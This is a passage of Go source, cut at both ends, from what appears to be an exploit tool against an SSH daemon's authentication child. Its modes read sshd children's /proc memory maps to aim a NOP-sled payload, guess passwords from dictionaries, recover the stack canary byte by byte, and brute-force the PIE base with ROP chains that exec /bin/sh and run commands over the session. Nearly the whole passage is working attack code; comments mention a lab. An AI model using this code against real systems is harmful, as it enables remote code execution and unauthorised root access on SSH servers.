							pid, r/2, lo, int64(i), delta, hi-lo)
						heapLo += delta
						found = true
					}
					mf.Close()
					if found {
						return true
					}
 					mark("heapaim no-marker pid=%d regions=%d", pid, len(regs)/2)
 				}
 				if !anyOk && aimfrom >= 0 {
 					// Every child refused both maps and mem: sweep the window
 					// the listener's own scan reported instead of stalling.
 					heapLo, heapHi = aimfrom, aimfrom+limitBytes
 					return true
 				}
 				return anyOk
 			}
			// The listener's own maps are not readable as webapp, and the auth
			// children only exist while some connection is authenticating, so
			// keep asking until one of them is alive: the sweep otherwise dies
			// before candidate zero is sent.
 		resolve := func() bool {
 			deadline := time.Now().Add(90 * time.Second)
				seen := map[int]string{}
				i := 0
				for {
					// sshd only keeps an auth child while some connection is
					// authenticating, and an idle pod has none: keep a throwaway
					// authentication in flight and scan at a high rate, because
					// the child lives only milliseconds.
 				if i%64 == 0 {
 					go func() {
 						// Two attempts as webapp, whose shadow field is "*":
 						// the password attempt fails, the keyboard-interactive
 						// one succeeds (the sshole behaviour), and only then
 						// does sshd-session drop to webapp. That child is the
 						// one whose maps and memory webapp can read, and it is
 						// forked from the same listener as the root children,
 						// so its chunk layout is the one the root candidates
						// are copied into. Send a long body so the marker the
						// leak scan looks for is actually present.
						cfg := &ssh.ClientConfig{
 							User:            probeuser,
 							HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
 							Timeout:         10 * time.Second,
  							Auth: []ssh.AuthMethod{
  								ssh.Password(probeBody),
  								ssh.KeyboardInteractive(func(_, _ string, qs []string, _ []bool) ([]string, error) {
  									r := make([]string, len(qs))
  									for i := range r {
  										r[i] = probeBody
  									}
  									return r, nil
  								}),
  							},
 						}
 						if c, e := ssh.Dial("tcp", host, cfg); e == nil {
 							time.Sleep(12 * time.Second)
 							c.Close()
 						}
 					}()
 				}
					i++
					variants := []string{"[auth]", "sshd-auth", "[priv]", "sshd"}
					if childname != "" {
						variants = append([]string{childname}, variants...)
					}
					for _, w := range variants {
						for _, p := range sshdAuthPids(w) {
							if p == 11 || seen[p] != "" {
								continue
							}
							if b, e := os.ReadFile(fmt.Sprintf("/proc/%d/comm", p)); e == nil {
								seen[p] = strings.TrimSpace(string(b))
								mark("heapaim saw pid=%d comm=%s want=%s", p, seen[p], w)
							}
						}
					}
					if resolveOnce() {
						aimed = true
						return true
					}
					if time.Now().After(deadline) {
						return false
					}
					time.Sleep(3 * time.Millisecond)
				}
			}
 			for atomic.LoadInt64(&cursor) < total {
 				// A readable session child only exists while one of the held
 				// probe connections is up, so keep asking rather than giving
 				// up the pass when a single 90 s window finds none.
 				for !resolve() {
 				}
					n := atomic.AddInt64(&cursor, 1) - 1
					if n >= total {
						return
					}
					addr := heapLo + n*stride
					if aimtop {
						addr = heapHi - (n+1)*stride
					}
					body := bodyAt(addr)
					atomic.AddInt64(&conns, 1)
					cfg := &ssh.ClientConfig{
						User:            user,
						HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
						Timeout:         20 * time.Second,
						Auth: []ssh.AuthMethod{
							// The pod's sshd offers password; a plain sshd
							// build may only offer keyboard-interactive.
							// Offering both costs nothing: the server
							// accepts the first one it supports.
							ssh.Password(body),
							ssh.KeyboardInteractive(func(_, _ string, _ []string, _ []bool) ([]string, error) {
								return []string{body}, nil
							}),
						},
					}
					// A reset is often just a random early drop under
					// MaxStartups rather than the crash the candidate is
					// meant to cause, so the same address is tried a few
					// times before the cursor moves on.
					var c *ssh.Client
					var err error
					verdict := "ok"
					for attempt := 0; attempt < 3; attempt++ {
						c, err = ssh.Dial("tcp", host, cfg)
						if err == nil {
							break
						}
						verdict = classify(err)
						if verdict != "reset (crash?)" && verdict != "eof" {
							break
						}
						if attempt < 2 {
							time.Sleep(time.Duration(delayMs+20) * time.Millisecond)
						}
					}
					if err == nil {
						s, e := c.NewSession()
						if e != nil {
							verdict = "session:" + e.Error()
						} else {
							out, _ := s.CombinedOutput(shellcmd)
							verdict = "shell:" + string(out)
							s.Close()
						}
						c.Close()
					}
					cmap.Store(verdict, true)
					fmt.Printf("heapaim conn n=%d conns=%d verdict=%s\n",
						n, atomic.LoadInt64(&conns), verdict)
					if verdict == "ok" || strings.HasPrefix(verdict, "session:") || strings.HasPrefix(verdict, "shell:") {
						mark("heapaim LOGGED IN n=%d %s", n, verdict)
						return
					}
				}
			}()
		}
		wg.Wait()
		var cs []string
		cmap.Range(func(k, v any) bool {
			cs = append(cs, fmt.Sprintf("%v=%v", k, v))
			return true
		})
		fmt.Printf("heapaim done n=%d conns=%d %v\n", atomic.LoadInt64(&cursor), atomic.LoadInt64(&conns), cs)

	case "ownscan":
		// Census mode: what does a login actually leave behind? Dial as
		// -probeuser and as -user with the same long body the sweep sends, keep
		// both connections open, then list every sshd child with its owner,
		// whether webapp can read its maps, and whether the marker the leak
		// scan searches for is present in its memory. This is the measurement
		// that decides whether the region model in heapaim can ever resolve.
		payload := buildPayload(cmd3)
		marker := []byte("\x01\x02SANTAMARKER12345678")
		sled := bytes.Repeat([]byte{0x90}, sledn)
		tail := (probelen - padn - sledn - len(payload)) &^ 7
		if tail < 8 {
			fmt.Printf("ownscan: padn=%d sledn=%d payload=%d leaves tail %d\n", padn, sledn, len(payload), tail)
			return
		}
		var bodyb []byte
		bodyb = append(bodyb, marker...)
		bodyb = append(bodyb, bytes.Repeat([]byte{'X'}, padn)...)
		bodyb = append(bodyb, sled...)
		bodyb = append(bodyb, payload...)
		for i := 0; i < tail/8; i++ {
			bodyb = append(bodyb, 'Z', 'Z', 'Z', 'Z', 'Z', 'Z', 'Z', 'Z')
		}
		body := string(bodyb)
		dialOne := func(who string) (*ssh.Client, error) {
			cfg := &ssh.ClientConfig{
				User:            who,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
				Auth: []ssh.AuthMethod{
					ssh.Password(body),
					ssh.KeyboardInteractive(func(_, _ string, qs []string, _ []bool) ([]string, error) {
						r := make([]string, len(qs))
						for i := range r {
							r[i] = body
						}
						return r, nil
					}),
				},
			}
			return ssh.Dial("tcp", host, cfg)
		}
		nconn := workers
		if nconn < 1 {
			nconn = 1
		}
		var kept []*ssh.Client
		for _, who := range []string{probeuser, user} {
			okc, badc := 0, 0
			var lastErr error
			for i := 0; i < nconn; i++ {
				c, e := dialOne(who)
				if e != nil {
					badc++
					lastErr = e
					continue
				}
				okc++
				kept = append(kept, c)
			}
			fmt.Printf("ownscan dial user=%s ok=%d fail=%d body=%d err=%v\n", who, okc, badc, len(body), lastErr)
		}
		scanOnce := func(tag string) {
			ds, e := os.ReadDir("/proc")
			if e != nil {
				fmt.Printf("ownscan %s readdir: %v\n", tag, e)
				return
			}
			for _, d := range ds {
				name := d.Name()
				if len(name) == 0 || name[0] < '0' || name[0] > '9' {
					continue
				}
				cb, e := os.ReadFile("/proc/" + name + "/comm")
				if e != nil || !strings.Contains(string(cb), "sshd") {
					continue
				}
				sb, _ := os.ReadFile("/proc/" + name + "/status")
				uid := "?"
				for _, ln := range strings.Split(string(sb), "\n") {
					if strings.HasPrefix(ln, "Uid:") {
						uid = strings.TrimSpace(strings.TrimPrefix(ln, "Uid:"))
					}
				}
				maps, me := os.ReadFile("/proc/" + name + "/maps")
				if me != nil {
					fmt.Printf("ownscan %s pid=%s comm=%s uid=%s nomaps %v\n", tag, name, strings.TrimSpace(string(cb)), uid, me)
					continue
				}
				// One readable child is the whole point: find the marker in it.
				hit, hitRegion := -1, ""
				for _, ln := range strings.Split(string(maps), "\n") {
					f := strings.Fields(ln)
					if len(f) < 2 || !strings.Contains(f[1], "w") {
						continue
					}
					lo, hi := int64(0), int64(0)
					fmt.Sscanf(f[0], "%x-%x", &lo, &hi)
					if hi <= lo || hi-lo > 32<<20 {
						continue
					}
					fm, e := os.Open("/proc/" + name + "/mem")
					if e != nil {
						continue
					}
					buf := make([]byte, hi-lo)
					n, e := fm.ReadAt(buf, lo)
					fm.Close()
					if e != nil && n < len(marker) {
						continue
					}
					if k := bytes.Index(buf[:n], marker); k >= 0 {
						hit = int(lo) + k
						hitRegion = fmt.Sprintf("%s len=%d", f[0], n)
						break
					}
				}
				fmt.Printf("ownscan %s pid=%s comm=%s uid=%s maps=%dbytes marker=%s %s\n",
					tag, name, strings.TrimSpace(string(cb)), uid, len(maps),
					func() string {
						if hit < 0 {
							return "absent"
						}
						return fmt.Sprintf("@0x%x", hit)
					}(), hitRegion)
			}
		}
		scanOnce("immediate")
		hold := 60
		if n, e := strconv.Atoi(pass); e == nil && n > 0 {
			hold = n
		}
		fmt.Printf("ownscan holding %d connections for %ds\n", len(kept), hold)
		for t := 0; t < hold; t += 5 {
			time.Sleep(5 * time.Second)
			scanOnce(fmt.Sprintf("t+%d", t+5))
		}
		for _, c := range kept {
			c.Close()
		}
		fmt.Println("ownscan done")
	case "perconn":
		// One candidate per connection, and the region the candidate is read
		// out of comes from the maps of the child that will actually receive
		// that password. The worker dials the socket first, which makes sshd
		// fork its sshd-session/sshd-auth children, then does the KEX, then
		// claims the newest unclaimed child of the name we care about and
		// reads /proc/<pid>/maps: the stack and the mmap'd chunk are randomised
		// per connection, so an address taken from any other child only matches
		// a small share of connections.
		payload := buildPayload(cmd3)
		marker := []byte("\x01\x02SANTAMARKER12345678")
		sled := bytes.Repeat([]byte{0x90}, sledn)
		stride := int64(sledn)
		if sweepStride > 0 {
			stride = sweepStride
		}
		if stride < 8 {
			stride = 8
		}
		tail := (pwlen - padn - sledn - len(payload)) &^ 7
		if tail < 8 {
			fmt.Printf("perconn: padn=%d sledn=%d payload=%d leaves tail %d, want at least 8\n",
				padn, sledn, len(payload), tail)
			return
		}
		bodyAt := func(addr int64) string {
			var b []byte
			b = append(b, bytes.Repeat([]byte{'X'}, padn)...)
			b = append(b, sled...)
			b = append(b, payload...)
			for i := 0; i < tail/8; i++ {
				b = append(b, byte(addr), byte(addr>>8), byte(addr>>16), byte(addr>>24),
					byte(addr>>32), byte(addr>>40), byte(addr>>48), byte(addr>>56))
			}
			return string(append(marker, b...))
		}
		var cursor int64
		var conns int64
		limitBytes := int64(fill)
		if limitBytes <= 0 {
			limitBytes = 1 << 20
		}
		total := limitBytes / stride
		var claimed sync.Map
		var cmap sync.Map
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/perconn.txt", "/app/data/perconn.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		go func() {
			for {
				time.Sleep(5 * time.Second)
				n := atomic.LoadInt64(&cursor)
				var cs []string
				cmap.Range(func(k, v any) bool {
					cs = append(cs, fmt.Sprintf("%v=%v", k, v))
					return true
				})
				fmt.Printf("perconn progress n=%d/%d conns=%d %v\n",
					n, total, atomic.LoadInt64(&conns), cs)
				if n >= total {
					return
				}
			}
		}()
		// claimChild waits for the child this connection just caused sshd to
		// fork. It matches on /proc/<pid>/comm so the tool's own processes, whose
		// command line also contains the child name, do not masquerade as
		// children, and it prefers sshd-auth (the process that runs crypt(3))
		// over sshd-session and the listener.
		lastGood := 0
		self := os.Getpid()
		// The children re-exec with a process title like
		// "sshd: /usr/local/sbin/sshd [auth]" while comm stays "sshd", so the
		// name has to be tried as comm, as the bare title token and as the
		// bracketed form.
		wants := []string{"[auth]", childname, "sshd-auth", "[priv]", "sshd"}
		claimChild := func() int {
			for _, want := range wants {
				// A fresh deadline per name: the auth child's title carries
				// "[auth]", not the -childname spelling, so every variant has
				// to get its own wait for the fork.
				deadline := time.Now().Add(300 * time.Millisecond)
				for time.Now().Before(deadline) {
					for _, pid := range sshdAuthPids(want) {
						if pid == self {
							continue
						}
						if _, dup := claimed.LoadOrStore(pid, true); dup {
							continue
						}
						lastGood = pid
						return pid
					}
					if want != wants[0] {
						break
					}
					time.Sleep(2 * time.Millisecond)
				}
			}
			return lastGood
		}
		releaseChild := func(pid int) {
			if pid > 0 {
				claimed.Delete(pid)
			}
		}
		// regionOf picks the same region index in this child that -regionN,
		// -regfromtop or -regsize names, using the ordering heapaim uses.
		regionOf := func(pid int) (int64, int64, int, bool) {
			mp, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
			if err != nil {
				return 0, 0, 0, false
			}
			var regs []int64
			var heapRng [2]int64
			var others [][2]int64
			for _, l := range strings.Split(string(mp), "\n") {
				f := strings.Fields(l)
				if len(f) < 2 || !strings.HasPrefix(f[1], "rw-p") {
					continue
				}
				rg := strings.SplitN(f[0], "-", 2)
				lo, _ := strconv.ParseInt(rg[0], 16, 64)
				hi, _ := strconv.ParseInt(rg[1], 16, 64)
				if hi <= lo || hi-lo > 64<<20 {
					continue
				}
				if strings.HasSuffix(l, "[heap]") {
					heapRng = [2]int64{lo, hi}
					continue
				}
				others = append(others, [2]int64{lo, hi})
			}
			if heapRng[1] > 0 {
				regs = append(regs, heapRng[0], heapRng[1])
			}
			for _, o := range others {
				regs = append(regs, o[0], o[1])
			}
			n := regionN
			if regfromtop >= 0 {
				n = len(regs)/2 - 1 - regfromtop
			}
			if regsize >= 0 {
				n = -1
				for r := 0; r+1 < len(regs); r += 2 {
					if regs[r+1]-regs[r] == regsize {
						n = r / 2
					}
				}
			}
			if n < 0 || 2*n+1 >= len(regs) {
				return 0, 0, n, false
			}
			return regs[2*n], regs[2*n+1], n, true
		}
		var wg sync.WaitGroup
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for atomic.LoadInt64(&cursor) < total {
					n := atomic.AddInt64(&cursor, 1) - 1
					if n >= total {
						return
					}
					// The first attempt is short and never crashes, so it makes
					// sshd fork the auth child; the second is keyboard-interactive,
					// whose callback runs when the request is about to go out on
					// that same child. It claims the child, reads its maps and
					// aims the body inside the region this connection owns.
					var pid, rn int
					var lo, hi, addr int64
					var nc net.Conn
					var e error
					// claimFor returns the child serving *this* connection: the
					// child inherits the accepted socket, so its fd table holds
					// the same socket inode that /proc/net/tcp lists for our
					// local port. Without that the aim would use another
					// connection's randomised layout and miss.
					claimFor := func() int {
						port := 0
						if nc != nil {
							if ta, ok := nc.LocalAddr().(*net.TCPAddr); ok {
								port = ta.Port
							}
						}
						for _, w := range wants {
							if p := childForPort(port, w); p > 0 {
								return p
							}
						}
						return claimChild()
					}
					ask := func(_, _ string, qs []string, _ []bool) ([]string, error) {
						pid = claimFor()
						var ok bool
						lo, hi, rn, ok = regionOf(pid)
						if !ok {
							return []string{"short"}, nil
						}
						addr = lo + n*stride
						if aimtop {
							addr = hi - (n+1)*stride
						}
						body := bodyAt(addr)
						ans := make([]string, len(qs))
						for i := range ans {
							ans[i] = body
						}
						return ans, nil
					}
					conf := &ssh.ClientConfig{
						User:            user,
						HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
						Timeout:         20 * time.Second,
						Auth: []ssh.AuthMethod{
							ssh.Password("short"),
							ssh.KeyboardInteractive(ask),
						},
					}
					atomic.AddInt64(&conns, 1)
					nc, e = net.DialTimeout("tcp", host, 20*time.Second)
					verdict := "ok"
					if e != nil {
						verdict = "dial:" + e.Error()
					}
					var cc ssh.Conn
					var chans <-chan ssh.NewChannel
					var reqs <-chan *ssh.Request
					if e == nil {
						cc, chans, reqs, e = ssh.NewClientConn(nc, host, conf)
					}
					if e == nil {
						cl := ssh.NewClient(cc, chans, reqs)
						s, se := cl.NewSession()
						if se != nil {
							verdict = "session:" + se.Error()
						} else {
							out, _ := s.CombinedOutput(shellcmd)
							verdict = "shell:" + string(out)
							s.Close()
						}
						cl.Close()
					} else {
						verdict = classify(e)
					}
					if nc != nil {
						nc.Close()
					}
					releaseChild(pid)
					cmap.Store(verdict, true)
					fmt.Printf("perconn conn n=%d pid=%d region=%d %#x..%#x addr=%#x verdict=%s\n",
						n, pid, rn, lo, hi, addr, verdict)
					if verdict == "ok" || strings.HasPrefix(verdict, "session:") ||
						strings.HasPrefix(verdict, "shell:") {
						mark("perconn LOGGED IN n=%d pid=%d addr=%#x %s", n, pid, addr, verdict)
						return
					}
				}
			}()
		}
		wg.Wait()
		var cs []string
		cmap.Range(func(k, v any) bool {
			cs = append(cs, fmt.Sprintf("%v=%v", k, v))
			return true
		})
		fmt.Printf("perconn done n=%d conns=%d %v\n", atomic.LoadInt64(&cursor), atomic.LoadInt64(&conns), cs)

	case "dict":

		// File-driven dictionary against the pod's own sshd, which runs its
		// auth child as root: -dictfile holds one candidate per line and the
		// first that logs in is written to -winfile. sshd-auth dies on the
		// candidate that overflows the DES key buffer, so the child that
		// serves a candidate is not the child that served the previous one.
		data, err := os.ReadFile(dictfile)
		if err != nil {
			fmt.Println("dictfile:", err)
			return
		}
		seen := map[string]bool{}
		for i, cand := range strings.Split(string(data), "\n") {
			cand = strings.TrimSpace(cand)
			if cand == "" || seen[cand] {
				continue
			}
			// musl's DES crypt only reads the first 8 bytes of the password.
			key := cand
			if len(key) > 8 {
				key = key[:8]
			}
			if seen[key] {
				continue
			}
			seen[key] = true
			out := attempt(host, user, cand, auth)
			if i%50 == 0 {
				fmt.Printf("%d %-24s %s\n", i, cand, out)
			}
			if out == "logind" {
				fmt.Printf("WINNER %s\n", cand)
				os.WriteFile(winfile, []byte(cand+"\n"), 0644)
				return
			}
		}
		fmt.Println("dict exhausted")
	case "pwlist":
		// Busybox sshd serves auth in the listener, so a wrong password
		// costs one connection and nothing else. -payload holds candidates
		// separated by spaces; the first that logs in is printed.
		for i, cand := range strings.Fields(payload) {
			out := attempt(host, user, cand, auth)
			fmt.Printf("%-3d %-24s %s\n", i, cand, out)
			if out == "logind" {
				return
			}
		}
	case "multi":
		// One USERAUTH_REQUEST per filler length, all on one connection, so a
		// single sshd-auth child serves them and dies on the first length that
		// overwrites the return address. Pair with gdb in the lab: the child
		// stops on SIGSEGV at the first crashing length.
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		for n := from; n < from+step; n++ {
			filler := fillerFor(pad, n)
			if field == "pass" {
				cfg.Auth = append(cfg.Auth, ssh.Password(pass+filler))
			} else {
				cfg.User = user + filler
				cfg.Auth = append(cfg.Auth, ssh.Password(pass))
			}
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("multi from=%d n=%d %s | %s\n", from, step, classify(err), firstLine(err.Error()))
			return
		}
		c.Close()
		fmt.Printf("multi from=%d n=%d alive\n", from, step)
	case "roptries":
		// Test base candidates inside one connection: the child that serves
		// the connection holds one canary and one PIE base, so all
		// candidates share them. -payload is filler-less hex for
		// canary + saved registers + chain; -from is the filler length. The
		// byte at -from+16, the low byte of the overwritten return address,
		// is replaced by the candidate. A run that reports logind means that
		// candidate's chain ran.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         25 * time.Second,
		}
		for i := 0; i < step; i++ {
			b := make([]byte, len(raw))
			copy(b, raw)
			b[16] = byte(i)
			cfg.Auth = append(cfg.Auth, ssh.Password(pass+filler+string(b)))
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("candidates=%d %s | %s\n", step, classify(err), firstLine(err.Error()))
			return
		}
		c.Close()
		fmt.Printf("logind after %d candidates: last low byte %02x\n", step, byte(step-1))
	case "peek":
		// Log in, then keep the connection busy with a slow command: the auth
		// child lives as long as the connection does, so while the command
		// runs its /proc entries can be read. The auth child's first mapping
		// is the PIE base a ROP chain needs, and its [stack] mapping is where
		// the overflowed frame sits.
		// With keyboard-interactive the child blocks waiting for our answer,
		// which is the moment to read it; with password auth the child stays
		// up while a session command runs.
		var method ssh.AuthMethod
		if auth == "kbd" {
			method = ssh.KeyboardInteractive(func(_, _ string, questions []string, _ []bool) ([]string, error) {
				replies := make([]string, len(questions))
				for i := range replies {
					replies[i] = pass
				}
				time.Sleep(time.Duration(delayMs) * time.Millisecond)
				peekChildren()
				return replies, nil
			})
		} else {
			method = ssh.Password(pass)
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{method},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         25 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("peek %s | %s\n", classify(err), firstLine(err.Error()))
			return
		}
		defer c.Close()
		fmt.Println("peek ok")
		hold, err := c.NewSession()
		if err != nil {
			fmt.Println("peek session:", err)
			return
		}
		defer hold.Close()
		go hold.Run(fmt.Sprintf("sleep %d", 1+delayMs/1000))
		time.Sleep(600 * time.Millisecond)
		peekChildren()
	case "base":
		// One connection per candidate from -base, 0x1000 apart. Each attempt
		// gets a fresh sshd-auth child with its own canary and PIE base, so a
		// candidate that reports something other than a crash is the one
		// whose chain ran: the child called execve("/bin/sh") and the shell
		// is reachable on that connection.
		filler := fillerFor(pad, from)
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			b := start + int64(i)*0x1000
			u, p := user, pass
			body := filler + string(chain(b))
			if field == "pass" {
				p += body
			} else {
				u += body
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("base=%#x -> %s\n", b, out)
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tries, start)
	case "map":
		// -prefix holds the exact bytes for the low region (buffer plus the
		// length field just after it), then filler runs on from there. The
		// password's crash starts at length 66 while 65 is clean, which fits
		// a 64-byte buffer followed by a size that must stay <= 65, so the
		// return address is further out and this finds which offsets matter.
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		for n := from; n <= to; n += step {
			var body []byte
			body = append(body, raw...)
			if n > len(raw) {
				body = append(body, []byte(fillerFor(pad, n-len(raw)))...)
			}
			u, p := user, pass
			if field == "pass" {
				p += string(body)
			} else {
				u += string(body)
			}
			out := attempt(host, u, p, auth)
			fmt.Printf("%-6d %s\n", n, out)
		}
	case "canary2":
		// Byte-by-byte canary recovery. The password covers only the canary
		// slot: filler up to -from, the guessed prefix, then zeros up to -to
		// (the saved rbp is left intact, so a correct prefix lets the child
		// return cleanly and the connection answers instead of crashing).
		filler := fillerFor(pad, from)
		if to <= from {
			to = from + 8
		}
		var prefix []byte
		for pos := from; pos < to; pos++ {
			found := -1
			for g := 0; g < 256; g++ {
				body := make([]byte, to)
				copy(body, filler)
				copy(body[from:], prefix)
				body[pos] = byte(g)
				u, p := user, pass
				if field == "pass" {
					p += string(body)
				} else {
					u += string(body)
				}
				out := attempt(host, u, p, auth)
				if out != "reset (crash?)" && out != "eof" {
					fmt.Printf("pos=%d guess=%02x -> %s\n", pos, g, out)
					found = g
					break
				}
			}
			if found < 0 {
				fmt.Printf("pos=%d no survivor\n", pos)
				return
			}
			prefix = append(prefix, byte(found))
		}
		fmt.Printf("canary=%s\n", hex.EncodeToString(prefix))
	case "chainn":
		// Several base candidates over ONE connection: sshd-auth serves every
		// USERAUTH_REQUEST in a single child (the lab allows 12 with
		// PasswordRetry), and they share one canary and one PIE base. The
		// first candidate whose chain restores rbp/rsp authenticates, so the
		// surviving index names the base.
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		batch := ntries
		if batch < 1 {
			batch = 12
		}
		tried := 0
		for tried < tries {
			var methods []ssh.AuthMethod
			for j := 0; j < batch && tried < tries; j++ {
				b := start + int64(tried)*0x1000
				u, p := user, pass
				if field == "pass" {
					p += string(fillerFor(pad, from)) + string(chain(b))
				} else {
					u += string(fillerFor(pad, from)) + string(chain(b))
				}
				methods = append(methods, ssh.Password(p))
				tried++
			}
			cfg := &ssh.ClientConfig{
				User:            user,
				Auth:            methods,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("SURVIVOR base=%#x shell said: %q\n", start+int64(tried-batch)*0x1000, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tried, start)
	case "chain2":
		// The slot at 64 behaves like a size, not a random canary: one byte
		// there (value <= 65) is clean while more bytes crash, and fixing it
		// to 01 makes every offset out to 152 answer the same. So the block
		// is: exact 8 bytes at 64 (-head, little-endian size), optional 8
		// bytes for the saved rbp (-rbpslot), then ret, rdi, execve.
		filler := fillerFor(pad, from)
		hb, err := decodeHex(head)
		if err != nil {
			fmt.Println("head:", err)
			return
		}
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			b := start + int64(i)*0x1000
			var body []byte
			body = append(body, []byte(filler)...)
			body = append(body, hb...)
			if len(hb) < 8 {
				body = append(body, []byte(fillerFor(pad, 8-len(hb)))...)
			}
			if rbpSlot {
				body = append(body, []byte(fillerFor(pad, 8))...)
			}
			body = append(body, chain(b)[16:]...)
			u, p := user, pass
			if field == "pass" {
				p += string(body)
			} else {
				u += string(body)
			}
			cfg := &ssh.ClientConfig{
				User:            u,
				Auth:            []ssh.AuthMethod{ssh.Password(p)},
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("base=%#x shell said: %q\n", b, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tries, start)
	case "chain":
		// Like base, but a candidate that survives is checked for a real
		// shell instead of only for a clean verdict: the chain exec'd
		// /bin/sh on this very connection, so the session channel is the
		// shell's stdio. Stops at the first candidate that answers.
		filler := fillerFor(pad, from)
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			b := start + int64(i)*0x1000
			u, p := user, pass
			if field == "pass" {
				p += filler + string(chain(b))
			} else {
				u += filler + string(chain(b))
			}
			cfg := &ssh.ClientConfig{
				User:            u,
				Auth:            []ssh.AuthMethod{ssh.Password(p)},
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         25 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("base=%#x shell said: %q\n", b, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tries, start)
	case "stackhitn":
		// stackhit batched over one connection: sshd-auth serves every
		// USERAUTH_REQUEST of a connection in the same child, so -ntries
		// consecutive 8-byte candidates share one handshake, one canary and
		// one stack layout. The first candidate that does not crash is
		// followed up with a session channel.
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		pb, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		batch := ntries
		if batch < 1 {
			batch = 6
		}
		var hb []byte
		if head != "" {
			var err error
			hb, err = decodeHex(head)
			if err != nil {
				fmt.Println("head:", err)
				return
			}
		}
		tried := 0
		for tried < tries {
			first := start + int64(tried)*int64(step)
			var methods []ssh.AuthMethod
			for j := 0; j < batch && tried < tries; j++ {
				b := start + int64(tried)*int64(step)
				var body []byte
				if pad == "nop" {
					body = append(body, bytes.Repeat([]byte{0x90}, from)...)
				} else {
					body = append(body, []byte(fillerFor(pad, from))...)
				}
				if len(hb) > 0 {
					body = append(body, hb...)
					if len(hb) < 8 {
